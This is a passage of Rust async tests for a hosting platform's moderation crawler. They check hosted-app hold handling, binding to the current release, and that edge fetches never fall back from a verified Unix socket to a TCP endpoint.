            &app,
            &fetch,
            Some(&jev),
            &test_cfg(),
            now,
            "https://hosted-one.outer.test/",
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Pass);
        assert!(
            effects.email_to.is_none(),
            "a hosted hold never mails a lift"
        );
        assert!(!effects.purge_host, "no hosted edge purge on a crawl");
        let state: String =
            sqlx::query_scalar("SELECT moderation_state FROM app WHERE id = 'hosted-1'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(state, "held", "only an admin lifts a hosted hold");
        let check: String = sqlx::query_scalar(
            "SELECT verdict FROM moderation_check WHERE app_id = 'hosted-1' \
             ORDER BY created_at DESC LIMIT 1",
        )
        .fetch_one(&pool)
        .await
        .unwrap();
        assert_eq!(check, "pass", "a real page is still evaluated");
        let (generation, ready): (i64, i64) = sqlx::query_as(
            "SELECT generation, ready_generation FROM app_hosted_policy WHERE app_id = 'hosted-1'",
        )
        .fetch_one(&pool)
        .await
        .unwrap();
        assert_eq!((generation, ready), (1, 1), "no policy bump without a lift");
    }

    /// A hosted app never falls back to a native loopback port: a ready
    /// shared proof selects the edge, and without the hosted crawl path it
    /// is simply not fetched.
    #[tokio::test]
    async fn crawl_fetch_binds_and_checks_the_hosted_release() {
        let stub = crate::platform::noite_stub::spawn().await;
        let noite = crate::platform::NoitePlatform::for_tests(&stub.base);
        let app = noite_app();
        let project = crate::platform::project_ref(&app).unwrap();
        noite
            .trigger_deploy(&project, "sha-one", "key-one", "test:release")
            .await
            .unwrap();
        let ingress = crawl_ingress();
        ingress.attest_for_tests();
        let hosted = HostedCrawl {
            edge_client: EdgeHttpClient::new("http://127.0.0.1:9").ok(),
            apps_domain: "outer.test".to_string(),
            edge_ready: Some(ingress),
            noite: Some(noite.clone()),
        };
        let (fetch, _) = hosted.fetch(&app, Duration::from_secs(5)).unwrap();
        assert_eq!(
            fetch.release_binding().await.unwrap().as_deref(),
            Some("sha-one")
        );
        assert!(fetch.release_current("sha-one").await.unwrap());
        noite
            .trigger_deploy(&project, "sha-two", "key-two", "test:release")
            .await
            .unwrap();
        assert!(!fetch.release_current("sha-one").await.unwrap());
        assert_eq!(
            fetch.release_binding().await.unwrap().as_deref(),
            Some("sha-two")
        );
    }

    #[test]
    fn hosted_apps_need_the_hosted_crawl_path() {
        let mut app = noite_app();
        assert!(fetch_for(&app, None, Duration::from_secs(5)).is_none());
        let hosted = hosted_crawl(
            "http://127.0.0.1:9",
            Some(EdgeIngress::attested_for_tests("127.0.0.1:9", 1)),
        );
        let (fetch, root) = fetch_for(&app, Some(&hosted), Duration::from_secs(5)).unwrap();
        assert!(matches!(fetch, CrawlFetch::Hosted(_)));
        assert_eq!(root, "https://hosted.outer.test/");
        app.platform = crate::platform::PlatformKind::Native;
        let (fetch, root) = fetch_for(&app, Some(&hosted), Duration::from_secs(5)).unwrap();
        assert!(matches!(fetch, CrawlFetch::Native(_)));
        assert_eq!(root, "https://hosted.outer.now/");
    }

    #[tokio::test]
    async fn hosted_crawl_socket_error_never_dials_the_tcp_edge() {
        use std::os::unix::fs::PermissionsExt as _;
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let base = format!("http://{addr}");
        let dir = tempfile::tempdir().unwrap();
        std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o700)).unwrap();
        let ingress = crawl_ingress();
        ingress.attest_for_tests();
        let client = EdgeHttpClient::with_socket(
            &base,
            crate::platform::edge_client::EdgeSocket {
                path: dir.path().join("missing.sock"),
                peer_uid: unsafe { libc::geteuid() },
                expected: addr,
            },
        )
        .unwrap();
        let fetch =
            EdgeFetch::with_client(client, "shop.outer.test", ingress, Duration::from_secs(2));
        assert!(fetch.fetch("/").await.is_err());
        assert!(
            tokio::time::timeout(Duration::from_millis(300), listener.accept())
                .await
                .is_err(),
            "a socket failure never falls back to the configured TCP edge"
        );
    }

    #[tokio::test]
    async fn hosted_crawl_wrong_endpoint_receives_no_http() {
        use std::os::unix::fs::PermissionsExt as _;
        let wrong = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let wrong_addr = wrong.local_addr().unwrap();
        let dir = tempfile::tempdir().unwrap();
        std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o700)).unwrap();
        let socket = dir.path().join("edge.sock");
        let path = socket.clone();
        let config = crate::platform::edge_connector::ConnectorConfig {
            socket: path,
            upstream: wrong_addr,
            allowed_peer_uid: unsafe { libc::geteuid() },
            max_connections: crate::platform::edge_connector::MAX_CONNECTIONS,
        };
        let task = tokio::spawn(async move {
            let _ = crate::platform::edge_connector::serve(config).await;
        });
        for _ in 0..200 {
            if std::fs::symlink_metadata(&socket).is_ok() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
        let expected: std::net::SocketAddr = "127.0.0.1:9".parse().unwrap();
        let base = format!("http://{expected}");
        let ingress = crawl_ingress();
        ingress.attest_for_tests();
        let client = EdgeHttpClient::with_socket(
            &base,
            crate::platform::edge_client::EdgeSocket {
                path: socket,
                peer_uid: unsafe { libc::geteuid() },
                expected,
            },
        )
        .unwrap();
        let fetch =
            EdgeFetch::with_client(client, "shop.outer.test", ingress, Duration::from_secs(2));
        assert!(fetch.fetch("/").await.is_err());
        assert!(
            tokio::time::timeout(Duration::from_millis(300), wrong.accept())
                .await
                .is_err(),
            "a mismatched connector endpoint receives no connection at all"
        );
        task.abort();
    }

    #[tokio::test]
    async fn hosted_crawl_transits_the_verified_socket() {
        use std::os::unix::fs::PermissionsExt as _;
        use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            let (mut sock, _) = listener.accept().await.unwrap();
            let mut buf = [0u8; 4096];
            let _ = sock.read(&mut buf).await;
            let _ = sock
            .write_all(
                b"HTTP/1.1 200 OK\r\ncontent-type: text/html\r\ncontent-length: 5\r\nconnection: close\r\n\r\nhello",
            )
            .await;
            let _ = sock.shutdown().await;
        });
        let dir = tempfile::tempdir().unwrap();
        std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o700)).unwrap();
        let socket = dir.path().join("edge.sock");
        let path = socket.clone();
        let config = crate::platform::edge_connector::ConnectorConfig {
            socket: path,
            upstream: addr,
            allowed_peer_uid: unsafe { libc::geteuid() },
            max_connections: crate::platform::edge_connector::MAX_CONNECTIONS,
        };
        let task = tokio::spawn(async move {
            let _ = crate::platform::edge_connector::serve(config).await;
        });
        for _ in 0..200 {
            if std::fs::symlink_metadata(&socket).is_ok() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
        let base = format!("http://{addr}");
        let client = EdgeHttpClient::with_socket(
            &base,
            crate::platform::edge_client::EdgeSocket {
                path: socket,
                peer_uid: unsafe { libc::geteuid() },
                expected: addr,
            },
        )
        .unwrap();
        let ingress = crawl_ingress();
        ingress.attest_for_tests();
        let fetch =
            EdgeFetch::with_client(client, "shop.outer.test", ingress, Duration::from_secs(2));
        let page = fetch.fetch("/").await.expect("verified socket transit");
        assert_eq!(page.status, 200);
        assert_eq!(page.content_type, "text/html");
        assert_eq!(page.body, b"hello");
        task.abort();
    }
}
